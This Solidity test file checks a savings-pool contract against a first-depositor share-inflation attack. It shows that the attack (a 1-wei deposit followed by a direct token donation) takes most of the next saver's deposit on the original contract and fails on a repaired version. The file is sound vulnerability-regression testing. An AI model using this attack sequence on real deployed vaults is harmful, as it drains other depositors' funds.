// SPDX-License-Identifier: Apache-2.0
pragma solidity 0.8.35;

import {SavingsPool, IToken} from "contracts/savingspool/SavingsPool.sol";
import {SavingsPool as SavingsPoolRepaired, IToken as RepairedToken} from "contracts/savingspool/SavingsPoolRepaired.sol";
import {expectReason} from "test/Reason.sol";

contract TestToken is IToken {
    mapping(address => uint256) public balanceOf;

    function give(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    /// No allowance is asked for. This token exists only for these tests.
    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract Saver {
    function join(SavingsPool pool, uint256 amount) external returns (uint256 units) {
        return pool.join(amount);
    }

    function leave(SavingsPool pool, uint256 units) external {
        pool.leave(units);
    }

    function send(IToken token, address to, uint256 amount) external {
        token.transfer(to, amount);
    }
}

contract SavingsPoolTest {
    /// The attack. It reverts when the attacker does not get what the attack is after.
    function attack(SavingsPool target) external {
        TestToken token = TestToken(address(target.token()));
        Saver attacker = new Saver();
        Saver saver = new Saver();
        token.give(address(attacker), 10 ether);
        token.give(address(saver), 1 ether);

        // The attacker joins with the smallest amount there is, then sends 2 tokens straight in.
        uint256 units = attacker.join(target, 1);
        attacker.send(token, address(target), 2 ether);

        // The next saver joins with 1 token, and then both take out what they can.
        uint256 got = saver.join(target, 1 ether);
        attacker.leave(target, units);
        if (got > 0) saver.leave(target, got);

        require(token.balanceOf(address(attacker)) > 10 ether, "the attacker made no profit");
        require(token.balanceOf(address(saver)) < 0.9 ether, "the next saver lost little or nothing");
    }

    function test_attack_works_on_savingspool() external {
        this.attack(new SavingsPool(new TestToken()));
    }

    /// The same steps against the repaired version. The reason is compared too, so a test that breaks by accident does not count.
    function test_same_attack_fails_on_repaired_savingspool() external {
        try this.attack(SavingsPool(address(new SavingsPoolRepaired(RepairedToken(address(new TestToken())))))) {
            revert("the attack still works");
        } catch Error(string memory reason) {
            expectReason(reason, "the attacker made no profit");
        }
    }

    function test_repaired_savingspool_still_works() external {
        TestToken token = new TestToken();
        SavingsPool pool = SavingsPool(address(new SavingsPoolRepaired(RepairedToken(address(token)))));
        Saver saver = new Saver();
        token.give(address(saver), 1 ether);

        uint256 units = saver.join(pool, 1 ether);
        saver.leave(pool, units);
        require(token.balanceOf(address(saver)) >= 1 ether - 1, "the saver did not get the deposit back");
    }
}
